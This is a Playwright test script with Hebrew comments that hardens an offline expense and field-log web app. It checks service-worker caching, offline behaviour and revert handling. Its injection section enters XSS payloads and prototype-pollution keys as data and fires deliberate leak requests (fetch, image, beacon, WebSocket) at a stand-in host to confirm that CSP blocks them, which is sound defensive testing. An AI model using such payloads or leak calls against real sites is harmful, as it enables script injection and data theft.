/**
 * תקיפה של «רישום שטח» בכרום אמיתי, מול dist. לא משנה קבצים. דורש build קודם.
 * node attack.mjs  (מתוך הריפו, או DIST_DIR=/path/to/dist)
 */
import { createRequire } from 'module';
import { createServer } from 'http';
import { readFileSync, existsSync, statSync } from 'fs';
import { join, extname, resolve } from 'path';

const require = createRequire(join(process.cwd(), 'package.json'));
const { chromium } = require('playwright-core');
const DIST = resolve(process.env.DIST_DIR ?? 'dist');
const CHROME = process.env.CHROME_PATH ?? '/usr/bin/google-chrome';
const PORT = 8252, ORIGIN = `http://localhost:${PORT}`, U = ORIGIN + '/shetach/';
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.webp': 'image/webp', '.webmanifest': 'application/manifest+json', '.woff2': 'font/woff2' };

let passed = 0, failed = 0;
const ok = (n, c, x = '') => { if (c) { passed++; console.log('✅ ' + n); } else { failed++; console.log('❌ ' + n + ' ' + x); } };
const info = (n, x) => console.log('ℹ️ ' + n + ': ' + x);
const finish = () => { console.log(`\n${passed} עברו · ${failed} נכשלו`); process.exit(failed ? 1 : 0); };
setTimeout(() => { failed++; console.log('❌ חריגה מ-55 שניות'); finish(); }, 55000).unref();

/* ── שרת עם מצבים: good · block (עמוד חסימה 200 לבקשות ה-SW) · gone (אחרי revert) · v2 · down ── */
let mode = 'good';
const f = (n) => readFileSync(join(DIST, 'shetach', n), 'utf8');
const fnv = (t) => { let h = 0x811c9dc5; for (let i = 0; i < t.length; i++) h = Math.imul(h ^ t.charCodeAt(i), 0x01000193); return (h >>> 0).toString(16).padStart(8, '0'); };
const html2 = f('index.html').replace('<title>', '<title>v2 ');
const sw2 = f('sw.js').replace(/shetach-[0-9a-f]{8}/, 'shetach-' + fnv(html2 + f('app.js') + f('style.css') + f('manifest.webmanifest')));
const server = createServer((req, res) => {
  if (mode === 'down') { req.socket.destroy(); return; }
  const [path, query = ''] = decodeURIComponent(req.url).split('?');
  const send = (type, body, code = 200) => { res.writeHead(code, { 'Content-Type': type, 'Cache-Control': 'max-age=600' }); res.end(body); };
  if (path === '/frame.html') return send('text/html', `<iframe src="${U}" width="800" height="900"></iframe>`);
  if (path === '/shetach') { res.writeHead(301, { Location: '/shetach/' }); res.end(); return; }
  if (path.startsWith('/shetach/')) {
    if (mode === 'gone') return send('text/html', 'GitHub 404', 404);
    if (mode === 'block' && query.startsWith('v=')) return send('text/html', '<!doctype html><title>blocked</title>BLOCKED BY FILTER');
    if (mode === 'v2' && path === '/shetach/') return send('text/html', html2);
    if (mode === 'v2' && path === '/shetach/sw.js') return send('text/javascript', sw2);
  }
  const p = join(DIST, path.endsWith('/') ? path + 'index.html' : path);
  if (!existsSync(p) || !statSync(p).isFile()) return send('text/html', '404', 404);
  send(MIME[extname(p)] ?? 'application/octet-stream', readFileSync(p));
});
await new Promise((r) => server.listen(PORT, r));

const browser = await chromium.launch({ executablePath: CHROME, args: ['--no-sandbox'] });
const fresh = async () => {
  const ctx = await browser.newContext({ viewport: { width: 800, height: 1280 }, locale: 'he-IL', timezoneId: 'Asia/Jerusalem' });
  ctx.setDefaultTimeout(6000);
  const pg = await ctx.newPage();
  pg.errs = []; pg.on('pageerror', (e) => pg.errs.push(e.message));
  return [ctx, pg];
};
const part = async (name, run) => {
  mode = 'good';
  const [ctx, pg] = await fresh();
  try { await run(pg, ctx); } catch (e) { ok(name + ' (נפל)', false, String(e.message).split('\n')[0]); }
  await ctx.close().catch(() => {});
};
const ready = (pg) => pg.getByText('✓ הדף שמור במכשיר').waitFor();
const home = (pg) => pg.getByRole('button', { name: 'קבלת כסף', exact: true }).waitFor();
const add = async (pg, what) => {
  await pg.getByRole('button', { name: 'הוצאה', exact: true }).click();
  await pg.getByLabel('מה קנית', { exact: true }).fill(what);
  await pg.getByRole('button', { name: 'שמירה', exact: true }).click();
  await pg.locator('.row', { hasText: what }).first().waitFor();
};
const has = (pg, what) => pg.locator('.row', { hasText: what }).first().waitFor().then(() => true, () => false);
const go = (pg, url) => pg.goto(url).then(() => true, () => false);
const regs = (pg) => pg.evaluate(async () => (await navigator.serviceWorker.getRegistrations()).map((r) => new URL(r.scope).pathname).sort().join());
/** מצב-סוויטה (webdriver) מונע מאורביט לרשום את ה-SW שלה, לכן רושמים ידנית את אותו קובץ */
const orbitSw = (pg) => pg.evaluate(async () => {
  await navigator.serviceWorker.register('/sw.js');
  await navigator.serviceWorker.ready;
  if (!navigator.serviceWorker.controller) await new Promise((r) => navigator.serviceWorker.addEventListener('controllerchange', r, { once: true }));
});

/* 1 ── מכשיר שכבר יש בו אורביט עם ה-SW שלה */
await part('אורביט קיימת', async (pg) => {
  await pg.goto(ORIGIN + '/'); await orbitSw(pg);
  await pg.reload(); await pg.waitForSelector('#root > *');
  await pg.goto(U); await ready(pg); await add(pg, 'א1');
  ok('ה-SW של הדף גובר בתיקייה שלו גם כשאורביט שולטת בשורש', (await pg.evaluate(() => navigator.serviceWorker.controller.scriptURL)).endsWith('/shetach/sw.js'));
  ok('מטמון אורביט לא נמחק', (await pg.evaluate(() => caches.keys())).includes('maor-pwa-v1'));
  await pg.goto(ORIGIN + '/'); await pg.waitForSelector('#root > *'); await pg.waitForTimeout(500);
  ok('רוצח-ה-SW של אורביט משאיר את שני הרישומים', await regs(pg) === '/,/shetach/', await regs(pg));
  ok('אורביט נשלטת רק בידי ה-SW שלה', (await pg.evaluate(() => navigator.serviceWorker.controller?.scriptURL ?? '')) === ORIGIN + '/sw.js');
  ok('בלי רענון כפוי של אורביט', await pg.evaluate(() => sessionStorage.getItem('maorSwKilled')) === null);
  mode = 'down';
  await go(pg, ORIGIN + '/'); ok('אורביט נפתחת בלי שרת', await pg.locator('#root > *').first().waitFor().then(() => true, () => false));
  await go(pg, U); ok('הדף נפתח בלי שרת', await has(pg, 'א1'));
  info('הכתובת בלי לוכסן, בלי שרת', await go(pg, ORIGIN + '/shetach') ? 'נפתחת' : 'לא נפתחת (מחוץ להיקף ה-SW)');
});

/* 2 ── עמוד חסימה של מסנן, 200, בדיוק כשה-SW מוריד את הקבצים */
await part('עמוד חסימה', async (pg) => {
  mode = 'block'; await pg.goto(U); await home(pg); await pg.waitForTimeout(1200);
  mode = 'good'; await go(pg, U); await go(pg, U);
  ok('עמוד חסימה עם 200 לא נתקע במטמון כאילו הוא הדף', await pg.getByRole('button', { name: 'קבלת כסף', exact: true }).waitFor({ timeout: 3000 }).then(() => true, () => false), (await pg.locator('body').innerText()).slice(0, 60));
});

/* 3 ── המטבח מוחק את כל המטמונים באתר */
await part('המטבח', async (pg) => {
  await pg.goto(U); await ready(pg); await add(pg, 'מ1');
  await pg.goto(ORIGIN + '/orbit/kitchen/');
  await pg.evaluate(async () => { await navigator.serviceWorker.register('sw.js'); await navigator.serviceWorker.ready; });
  await pg.waitForTimeout(800);
  const left = await pg.evaluate(() => caches.keys());
  info('מטמונים אחרי ביקור במטבח', left.join() + (left.some((k) => k.startsWith('shetach-')) ? '' : ' (המטמון של הדף נמחק, באג קודם במטבח)'));
  await pg.goto(U); await ready(pg);
  mode = 'down'; await go(pg, U); ok('אחרי המטבח ופתיחה אחת עם רשת: עובד בלי שרת והרישום שם', await has(pg, 'מ1'));
});

/* 4 ── revert ואז פרסום מחדש */
await part('revert', async (pg) => {
  await pg.goto(U); await ready(pg); await add(pg, 'ר1');
  mode = 'gone';
  const upd = await pg.evaluate(async () => (await navigator.serviceWorker.getRegistration()).update().then(() => 'ok', (e) => e.name));
  info('עדכון SW כשהקובץ מחזיר 404', upd);
  await go(pg, U); ok('אחרי revert (404) הדף והרישומים עדיין נפתחים', await has(pg, 'ר1'));
  ok('הרישום של ה-SW נשאר', (await regs(pg)).includes('/shetach/')); await add(pg, 'ר2');
  mode = 'v2';
  await go(pg, U);
  await pg.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update().catch(() => {}); });
  await pg.waitForTimeout(1500); await go(pg, U);
  ok('פרסום מחדש נקלט, והרישומים נשארו', (await pg.title()).startsWith('v2') && await has(pg, 'ר1') && await has(pg, 'ר2'), await pg.title());
  ok('נשאר רק המטמון של הגרסה החדשה', (await pg.evaluate(() => caches.keys())).filter((k) => k.startsWith('shetach-')).length === 1);
});

/* 5 ── טיוטה פגומה או ממבנה ישן */
await part('טיוטה', async (pg) => {
  await pg.goto(U); await home(pg); await add(pg, 'ט1');
  await pg.evaluate(() => { window.addEventListener('pagehide', () => sessionStorage.setItem('fieldlog.draft', '{"tab":0,"task":{"text":""}}')); });
  await pg.reload(); await pg.waitForTimeout(500);
  const first = await has(pg, 'ט1'); await pg.reload(); const again = await has(pg, 'ט1');
  ok('טיוטה ממבנה אחר לא משביתה את הדף', first && again, `בפתיחה: ${first}, אחרי רענון: ${again}, ${pg.errs[0] ?? ''}`);
});

/* 6 ── הזרקה, CSP ואחסון */
await part('הזרקה', async (pg, ctx) => {
  const out = []; ctx.on('request', (r) => { if (!r.url().startsWith(ORIGIN) && !r.url().startsWith('blob:')) out.push(r.url()); });
  await pg.goto(U); await ready(pg);
  for (const t of ['<img src=x onerror="window.__x=1">', '"><script>window.__x=1</script>', '__proto__', 'constructor']) await add(pg, t);
  await pg.getByRole('button', { name: 'שעות עבודה', exact: true }).click();
  for (const n of ['__proto__', '<svg onload=window.__x=1>']) {
    await pg.getByRole('button', { name: 'הוספה', exact: true }).first().click();
    await pg.locator('.dialog input').fill(n); await pg.locator('.dialog').getByRole('button', { name: 'הוספה', exact: true }).click();
    await pg.getByRole('button', { name: n + '  ▼' }).waitFor();
  }
  await pg.reload(); await pg.waitForTimeout(500);
  ok('טקסט זדוני מוצג כטקסט, גם מטיוטה', await pg.evaluate(() => window.__x === undefined && !document.querySelector('#app img,#app svg,#app script') && ({}).polluted === undefined));
  const csp = await pg.evaluate(async () => {
    const r = {}; const u = 'https://example.invalid/?leak';
    r.fetch = await fetch(u).then(() => 'open', () => 'blocked'); r.self = await fetch('/version.json').then(() => 'open', () => 'blocked');
    r.img = await new Promise((d) => { const i = new Image(); i.onload = () => d('open'); i.onerror = () => d('blocked'); i.src = u; });
    try { new WebSocket('wss://example.invalid'); r.ws = 'created'; } catch { r.ws = 'blocked'; }
    navigator.sendBeacon(u, 'x');
    const s = document.createElement('script'); s.textContent = 'window.__inline=1'; document.body.appendChild(s); r.inline = window.__inline ? 'open' : 'blocked';
    const fr = document.createElement('iframe'); fr.src = u; document.body.appendChild(fr);
    const l = document.createElement('link'); l.rel = 'prefetch'; l.href = u; document.head.appendChild(l);
    await new Promise((d) => setTimeout(d, 500)); return r;
  });
  ok('CSP חוסם fetch, תמונה וסקריפט מוטבע', csp.fetch === 'blocked' && csp.self === 'blocked' && csp.img === 'blocked' && csp.inline === 'blocked', JSON.stringify(csp));
  info('בקשות החוצה שנראו בזמן נסיון דליפה מכוון (גם חסומות)', out.join(' ') || 'אין');
  ok('הכתובת וההיסטוריה בלי טקסט שהוקלד', !(await pg.evaluate(() => location.href + document.title + JSON.stringify(history.state))).includes('__proto__'));
  await pg.goto(ORIGIN + '/');
  info('אורביט, אותו origin, יכולה לקרוא את הרישומים', String(await pg.evaluate(() => new Promise((d) => { const r = indexedDB.open('fieldlog'); r.onsuccess = () => { const q = r.result.transaction('entries').objectStore('entries').count(); q.onsuccess = () => { r.result.close(); d(q.result); }; }; r.onerror = () => d('לא'); }))));
  /* מסגרת מאתר אחר */
  await pg.goto(`http://127.0.0.1:${PORT}/frame.html`);
  const fr = pg.frames().find((x) => x.url().startsWith(U)); await pg.waitForTimeout(1200);
  const seen = fr ? await fr.locator('body').innerText() : '';
  info('נטען במסגרת של אתר זר', seen.includes('קבלת כסף') ? 'כן' : 'לא');
  ok('מסגרת זרה לא מציגה את הרישומים של הטאבלט', !seen.includes('constructor'), seen.slice(0, 80));
});

/* 7 ── אורביט ודף פתוחים יחד: אין חסימת IndexedDB, ושאילתה לא משנה דבר */
await part('יחד', async (pg, ctx) => {
  await pg.goto(U + '?org=x&FIELDLOG_STORE=1#admin'); await ready(pg); await add(pg, 'י1');
  const o = await ctx.newPage(); const errs = []; o.on('pageerror', (e) => errs.push(e.message));
  await o.goto(ORIGIN + '/?org=demo'); await o.waitForSelector('#root > *'); await o.waitForTimeout(800);
  ok('אורביט נטענת כשהדף פתוח בלשונית אחרת', errs.length === 0, errs.join(' · '));
  await add(pg, 'י2'); ok('והדף ממשיך לשמור', await has(pg, 'י1'));
  ok('בלי שגיאות JavaScript בדף', pg.errs.length === 0, pg.errs.join(' · '));
});

await browser.close(); server.closeAllConnections(); server.close();
finish();
